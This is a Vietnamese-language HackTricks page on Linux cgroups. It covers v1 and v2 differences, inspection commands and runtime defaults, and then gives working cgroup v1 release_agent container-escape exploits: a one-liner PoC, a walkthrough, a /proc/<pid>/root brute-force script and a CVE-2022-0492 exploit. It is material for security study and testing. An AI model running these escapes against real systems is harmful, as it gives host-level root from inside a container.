# <span class="translation-source-anchor" id="cgroups"></span>nhóm điều khiển

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Tổng quan

**Nhóm điều khiển** Linux là cơ chế của nhân dùng để nhóm các tiến trình lại với nhau nhằm theo dõi, giới hạn, ưu tiên và thực thi chính sách. Nếu namespace chủ yếu dùng để cô lập góc nhìn về tài nguyên, thì cgroups chủ yếu chi phối **mức độ** tài nguyên mà một tập hợp tiến trình có thể tiêu thụ và trong một số trường hợp, **những loại tài nguyên nào** mà chúng có thể tương tác. Container liên tục dựa vào cgroups, ngay cả khi người dùng không trực tiếp xem đến chúng, vì hầu hết mọi runtime hiện đại đều cần một cách để báo cho nhân rằng "các tiến trình này thuộc về workload này, và đây là những quy tắc tài nguyên áp dụng cho chúng".

Đó là lý do các công cụ quản lý container đặt container mới vào một cây con cgroup riêng. Khi cây tiến trình đã nằm ở đó, runtime có thể giới hạn bộ nhớ, giới hạn số PID, đặt trọng số mức sử dụng CPU, điều tiết I/O và hạn chế quyền truy cập thiết bị. Trong môi trường production, điều này thiết yếu cả để bảo đảm an toàn cho nhiều tenant lẫn để duy trì vận hành ngăn nắp. Container không có các biện pháp kiểm soát tài nguyên phù hợp có thể làm cạn kiệt bộ nhớ, khiến hệ thống ngập trong tiến trình hoặc chiếm dụng CPU và I/O, gây mất ổn định cho máy chủ hoặc các workload lân cận.

Xét về bảo mật, cgroups quan trọng theo hai cách riêng biệt. Thứ nhất, việc thiếu giới hạn tài nguyên hoặc đặt giới hạn kém tạo điều kiện cho các cuộc tấn công từ chối dịch vụ dễ thực hiện. Thứ hai, một số tính năng cgroup, đặc biệt trong các cấu hình **cgroup v1** cũ, trước đây đã tạo ra các phương thức thoát container mạnh mẽ khi có thể ghi vào chúng từ bên trong container.

## <span class="translation-source-anchor" id="v1-vs-v2"></span>v1 so với v2

Hiện có hai mô hình cgroup chính. **cgroup v1** cung cấp nhiều hệ phân cấp bộ điều khiển; các bài viết cũ về khai thác thường xoay quanh những ngữ nghĩa kỳ lạ, đôi khi quá mạnh mẽ của mô hình này. **cgroup v2** giới thiệu một hệ phân cấp thống nhất hơn và nhìn chung có cách hoạt động gọn gàng hơn. Các bản phân phối hiện đại ngày càng ưu tiên cgroup v2, nhưng môi trường pha trộn hoặc cũ vẫn tồn tại, nghĩa là cả hai mô hình vẫn cần được lưu ý khi kiểm tra các hệ thống thực tế.

Sự khác biệt này rất quan trọng vì một số vụ thoát container nổi tiếng nhất, chẳng hạn như việc lạm dụng **`release_agent`** trong cgroup v1, gắn chặt với cách hoạt động của cgroup cũ. Người đọc thấy một bài viết trên blog về khai thác cgroup rồi áp dụng máy móc vào hệ thống hiện đại chỉ dùng cgroup v2 có thể sẽ hiểu sai những gì thực sự có thể xảy ra trên mục tiêu.

Để tìm hiểu về hành vi lạm dụng việc vào namespace cgroup v2 liên quan đến descriptor di chuyển được kế thừa, xem [namespace cgroup](namespaces/cgroup-namespace.md#inherited-cgroup-v2-migration-descriptors).

## <span class="translation-source-anchor" id="inspection"></span>Kiểm tra

Cách nhanh nhất để xem shell hiện tại của bạn đang ở đâu là:

```bash
cat /proc/self/cgroup
findmnt -T /sys/fs/cgroup
```

Tệp `/proc/self/cgroup` hiển thị các đường dẫn cgroup gắn với tiến trình hiện tại. Trên máy chủ hiện đại dùng cgroup v2, bạn thường sẽ thấy một mục thống nhất. Trên máy chủ cũ hoặc máy chủ lai, bạn có thể thấy nhiều đường dẫn bộ điều khiển v1. Khi đã biết đường dẫn, bạn có thể kiểm tra các tệp tương ứng trong `/sys/fs/cgroup` để xem giới hạn và mức sử dụng hiện tại.

Trên máy chủ cgroup v2, các lệnh sau rất hữu ích:

```bash
ls -l /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers
cat /sys/fs/cgroup/cgroup.subtree_control
```

Các tệp này cho biết những bộ điều khiển nào tồn tại và bộ điều khiển nào được ủy quyền cho các cgroup con. Mô hình ủy quyền này rất quan trọng trong môi trường rootless và do systemd quản lý, nơi runtime có thể chỉ kiểm soát được một phần chức năng cgroup mà hệ thống phân cấp cha thực sự ủy quyền.

## <span class="translation-source-anchor" id="lab"></span>Thực hành

Một cách để quan sát cgroup trong thực tế là chạy một container bị giới hạn bộ nhớ:

```bash
docker run --rm -it --memory=256m debian:stable-slim bash
cat /proc/self/cgroup
cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory.limit_in_bytes 2>/dev/null
```

Bạn cũng có thể thử một container bị giới hạn số PID:

```bash
docker run --rm -it --pids-limit=64 debian:stable-slim bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
```

Những ví dụ này hữu ích vì giúp liên hệ cờ runtime với giao diện tệp của kernel. Runtime không thực thi quy tắc một cách kỳ diệu; nó ghi các thiết lập cgroup liên quan rồi để kernel áp dụng chúng cho cây tiến trình.

## <span class="translation-source-anchor" id="runtime-usage"></span>Cách sử dụng trong runtime

Docker, Podman, containerd và CRI-O đều dựa vào cgroup trong hoạt động thông thường. Sự khác biệt thường không nằm ở việc chúng có dùng cgroup hay không, mà ở **các giá trị mặc định được chọn**, **cách chúng tương tác với systemd**, **cách hoạt động của việc ủy quyền trong chế độ rootless** và **mức độ cấu hình được kiểm soát ở cấp engine so với cấp điều phối**.

Trong Kubernetes, các yêu cầu và giới hạn tài nguyên cuối cùng sẽ trở thành cấu hình cgroup trên node. Đường đi từ YAML của Pod đến việc kernel thực thi quy tắc đi qua kubelet, runtime CRI và runtime OCI, nhưng cgroup vẫn là cơ chế của kernel cuối cùng áp dụng quy tắc đó. Trong môi trường Incus/LXC, cgroup cũng được sử dụng rộng rãi, đặc biệt vì các container hệ thống thường có cây tiến trình phong phú hơn và kỳ vọng vận hành giống máy ảo hơn.

## <span class="translation-source-anchor" id="misconfigurations-and-breakouts"></span>Cấu hình sai và thoát khỏi container

Câu chuyện bảo mật kinh điển về cgroup xoay quanh cơ chế **`release_agent` có thể ghi của cgroup v1** . Trong mô hình đó, nếu kẻ tấn công có thể ghi vào các tệp cgroup phù hợp, bật `notify_on_release` và kiểm soát đường dẫn được lưu trong `release_agent`, kernel có thể kết thúc bằng việc thực thi một đường dẫn do kẻ tấn công chọn trong các namespace ban đầu trên máy chủ khi cgroup trở nên trống. Đó là lý do các bài viết cũ chú trọng nhiều đến quyền ghi của bộ điều khiển cgroup, tùy chọn gắn kết và các điều kiện về namespace/capability.

Ngay cả khi không có `release_agent`, sai sót về cgroup vẫn đáng lo ngại. Quyền truy cập thiết bị quá rộng có thể khiến các thiết bị của máy chủ có thể truy cập được từ container. Thiếu giới hạn bộ nhớ và PID có thể biến một lần thực thi mã đơn giản thành một cuộc tấn công từ chối dịch vụ (DoS) trên máy chủ. Việc ủy quyền cgroup yếu trong các tình huống rootless cũng có thể khiến người phòng thủ lầm tưởng rằng đã có một hạn chế, trong khi runtime thực tế chưa bao giờ có khả năng áp dụng hạn chế đó.

### <span class="translation-source-anchor" id="release_agent-background"></span>Thông tin cơ bản về `release_agent`

Kỹ thuật `release_agent` chỉ áp dụng cho **cgroup v1**. Ý tưởng cơ bản là khi tiến trình cuối cùng trong một cgroup thoát và `notify_on_release=1` được đặt, kernel sẽ thực thi chương trình có đường dẫn được lưu trong `release_agent`. Việc thực thi đó diễn ra trong **các namespace ban đầu trên máy chủ**, nhờ vậy một `release_agent` có thể ghi được trở thành phương thức thoát khỏi container.

Để kỹ thuật này hoạt động, kẻ tấn công thường cần:

- một hệ phân cấp **cgroup v1** có thể ghi được
- khả năng tạo hoặc sử dụng một cgroup con
- khả năng thiết lập `notify_on_release`
- khả năng ghi một đường dẫn vào `release_agent`
- một đường dẫn được phân giải thành tệp thực thi theo góc nhìn của máy chủ

### <span class="translation-source-anchor" id="classic-poc"></span>PoC kinh điển

PoC một dòng kinh điển là:<sup>[[1]](#references)</sup>

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"
echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo "$t/c" > "$d/release_agent"
cat <<'EOF' > /c
#!/bin/sh
ps aux > "$t/o"
EOF
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

PoC này ghi đường dẫn payload vào `release_agent`, kích hoạt việc giải phóng cgroup rồi đọc lại tệp đầu ra được tạo trên máy chủ.

### <span class="translation-source-anchor" id="readable-walk-through"></span>Hướng dẫn từng bước dễ hiểu

Cùng ý tưởng đó sẽ dễ hiểu hơn khi được chia thành các bước.<sup>[[1]](#references)</sup>

1. Tạo và chuẩn bị một cgroup có thể ghi:

```bash
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp    # or memory if available in v1
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
```

2. Xác định đường dẫn trên máy chủ tương ứng với hệ thống tệp của container:

```bash
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```

3. Đặt một payload có thể được nhìn thấy qua đường dẫn trên máy chủ:

```bash
cat <<'EOF' > /cmd
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd
```

4. Kích hoạt thực thi bằng cách làm cho cgroup trống:

```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output
```

Kết quả là payload được thực thi ở phía máy chủ với đặc quyền root của máy chủ. Trong một khai thác thực tế, payload thường ghi một tệp chứng minh, tạo một reverse shell hoặc sửa đổi trạng thái của máy chủ.

### <span class="translation-source-anchor" id="relative-path-variant-using-procpidroot"></span>Biến thể đường dẫn tương đối sử dụng `/proc/<pid>/root`

Trong một số môi trường, đường dẫn trên máy chủ đến hệ thống tệp của container không rõ ràng hoặc bị trình điều khiển lưu trữ che khuất. Trong trường hợp đó, có thể biểu diễn đường dẫn payload thông qua `/proc/<pid>/root/...`, trong đó `<pid>` là PID trên máy chủ thuộc về một tiến trình trong container hiện tại. Đó là cơ sở của biến thể dò vét cạn đường dẫn tương đối:<sup>[[2]](#references)</sup>

```bash
#!/bin/sh

OUTPUT_DIR="/"
MAX_PID=65535
CGROUP_NAME="xyx"
CGROUP_MOUNT="/tmp/cgrp"
PAYLOAD_NAME="${CGROUP_NAME}_payload.sh"
PAYLOAD_PATH="${OUTPUT_DIR}/${PAYLOAD_NAME}"
OUTPUT_NAME="${CGROUP_NAME}_payload.out"
OUTPUT_PATH="${OUTPUT_DIR}/${OUTPUT_NAME}"

sleep 10000 &

cat > ${PAYLOAD_PATH} << __EOF__
#!/bin/sh
OUTPATH=\$(dirname \$0)/${OUTPUT_NAME}
ps -eaf > \${OUTPATH} 2>&1
__EOF__

chmod a+x ${PAYLOAD_PATH}

mkdir ${CGROUP_MOUNT}
mount -t cgroup -o memory cgroup ${CGROUP_MOUNT}
mkdir ${CGROUP_MOUNT}/${CGROUP_NAME}
echo 1 > ${CGROUP_MOUNT}/${CGROUP_NAME}/notify_on_release

TPID=1
while [ ! -f ${OUTPUT_PATH} ]
do
  if [ $((${TPID} % 100)) -eq 0 ]
  then
    echo "Checking pid ${TPID}"
    if [ ${TPID} -gt ${MAX_PID} ]
    then
      echo "Exiting at ${MAX_PID}"
      exit 1
    fi
  fi
  echo "/proc/${TPID}/root${PAYLOAD_PATH}" > ${CGROUP_MOUNT}/release_agent
  sh -c "echo \$\$ > ${CGROUP_MOUNT}/${CGROUP_NAME}/cgroup.procs"
  TPID=$((${TPID} + 1))
done

sleep 1
cat ${OUTPUT_PATH}
```

Mẹo liên quan ở đây không nằm ở việc dò vét cạn mà ở dạng đường dẫn: `/proc/<pid>/root/...` cho phép kernel phân giải một tệp bên trong hệ thống tệp của container từ namespace của máy chủ, ngay cả khi chưa biết trước đường dẫn lưu trữ trực tiếp trên máy chủ.

### <span class="translation-source-anchor" id="cve-2022-0492-variant"></span>Biến thể CVE-2022-0492

Năm 2022, CVE-2022-0492 cho thấy thao tác ghi vào `release_agent` trong cgroup v1 không kiểm tra đúng `CAP_SYS_ADMIN` trong user namespace **ban đầu** . Điều này khiến kỹ thuật dễ thực hiện hơn nhiều trên các kernel dễ bị tấn công, vì một tiến trình trong container có thể gắn một hệ phân cấp cgroup và ghi vào `release_agent` mà không cần có đặc quyền trong user namespace của máy chủ.<sup>[[3]](#references)</sup>

Khai thác tối giản:

```bash
apk add --no-cache util-linux
unshare -UrCm sh -c '
  mkdir /tmp/c
  mount -t cgroup -o memory none /tmp/c
  echo 1 > /tmp/c/notify_on_release
  echo /proc/self/exe > /tmp/c/release_agent
  (sleep 1; echo 0 > /tmp/c/cgroup.procs) &
  while true; do sleep 1; done
'
```

Trên kernel dễ bị tấn công, máy chủ thực thi `/proc/self/exe` với đặc quyền root của máy chủ.

Để khai thác trong thực tế, trước tiên hãy kiểm tra xem môi trường còn để lộ các đường dẫn cgroup-v1 có thể ghi hoặc quyền truy cập thiết bị nguy hiểm hay không:

```bash
mount | grep cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
ls -l /dev | head -n 50
```

Nếu `release_agent` tồn tại và có thể ghi, bạn đã ở trong phạm vi có thể thoát khỏi container theo cách cũ:

```bash
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name cgroup.procs 2>/dev/null | head
```

Nếu đường dẫn cgroup không giúp thoát khỏi container, mục đích sử dụng thực tế tiếp theo thường là từ chối dịch vụ hoặc trinh sát:

```bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
cat /sys/fs/cgroup/memory.max 2>/dev/null
cat /sys/fs/cgroup/cpu.max 2>/dev/null
```

Các lệnh này nhanh chóng cho biết workload có khả năng tạo fork bomb, tiêu thụ bộ nhớ mạnh tay hoặc lạm dụng giao diện cgroup cũ có quyền ghi hay không.

## <span class="translation-source-anchor" id="checks"></span>Kiểm tra

Khi đánh giá một mục tiêu, mục đích của việc kiểm tra cgroup là xác định mô hình cgroup nào đang được sử dụng, container có thấy các đường dẫn bộ điều khiển có thể ghi hay không, và liệu các cơ chế thoát khỏi container cũ như `release_agent` có còn liên quan hay không.

```bash
cat /proc/self/cgroup                                      # Current process cgroup placement
mount | grep cgroup                                        # cgroup v1/v2 mounts and mount options
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null   # Legacy v1 breakout primitive
cat /proc/1/cgroup                                         # Compare with PID 1 / host-side process layout
```

Những điểm đáng chú ý ở đây:

- Nếu `mount | grep cgroup` hiển thị **cgroup v1**, các tài liệu hướng dẫn khai thác thoát khỏi container cũ sẽ trở nên phù hợp hơn.
- Nếu `release_agent` tồn tại và có thể truy cập, cần điều tra sâu hơn ngay.
- Nếu hệ phân cấp cgroup hiển thị có quyền ghi và container cũng có các capability mạnh, môi trường này cần được rà soát kỹ hơn nhiều.

Nếu phát hiện **cgroup v1**, các điểm gắn bộ điều khiển có quyền ghi và container cũng có capability mạnh hoặc cơ chế bảo vệ seccomp/AppArmor yếu, tổ hợp này cần được chú ý cẩn thận. cgroups thường bị xem là một chủ đề quản lý tài nguyên nhàm chán, nhưng trong lịch sử, chúng đã góp mặt trong một số chuỗi thoát khỏi container giàu tính bài học nhất, chính vì ranh giới giữa “kiểm soát tài nguyên” và “tác động đến máy chủ” không phải lúc nào cũng rõ ràng như mọi người vẫn nghĩ.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Cấu hình mặc định của runtime

| Runtime / nền tảng | Trạng thái mặc định | Hành vi mặc định | Các cách làm suy yếu phổ biến theo cách thủ công |
| --- | --- | --- | --- |
| Docker Engine | Được bật theo mặc định | Các container được tự động đưa vào cgroups; giới hạn tài nguyên là tùy chọn, trừ khi được thiết lập bằng các cờ | bỏ qua `--memory`, `--pids-limit`, `--cpus`, `--blkio-weight`; `--device`; `--privileged` |
| Podman | Được bật theo mặc định | `--cgroups=enabled` là mặc định; giá trị mặc định của không gian tên cgroup thay đổi tùy theo phiên bản cgroup (`private` trên cgroup v2, `host` trên một số cấu hình cgroup v1) | `--cgroups=disabled`, `--cgroupns=host`, quyền truy cập thiết bị được nới lỏng, `--privileged` |
| Kubernetes | Được bật theo mặc định thông qua runtime | Pod và container được runtime của nút đặt vào cgroup; khả năng kiểm soát tài nguyên chi tiết phụ thuộc vào `resources.requests` / `resources.limits` | bỏ qua yêu cầu/giới hạn tài nguyên, quyền truy cập thiết bị đặc quyền, cấu hình sai runtime cấp máy chủ |
| containerd / CRI-O | Được bật theo mặc định | cgroup là một phần trong hoạt động quản lý vòng đời thông thường | các cấu hình runtime trực tiếp nới lỏng quyền kiểm soát thiết bị hoặc cung cấp giao diện cgroup v1 cũ có thể ghi |

Điểm khác biệt quan trọng là **sự tồn tại của cgroup** thường là mặc định, trong khi **các giới hạn tài nguyên hữu ích** thường là tùy chọn, trừ khi được cấu hình rõ ràng.



## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Tìm hiểu về việc thoát khỏi container Docker](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/)
- [2] [Thoát khỏi container đặc quyền - release_agent của Control Groups](https://blog.ajxchapman.com/posts/2020/11/19/privileged-container-escape.html)
- [3] [Lỗ hổng Linux mới CVE-2022-0492 ảnh hưởng đến Cgroups: Container có thể thoát ra ngoài không?](https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/)
{{#include ../../../../banners/hacktricks-training.md}}
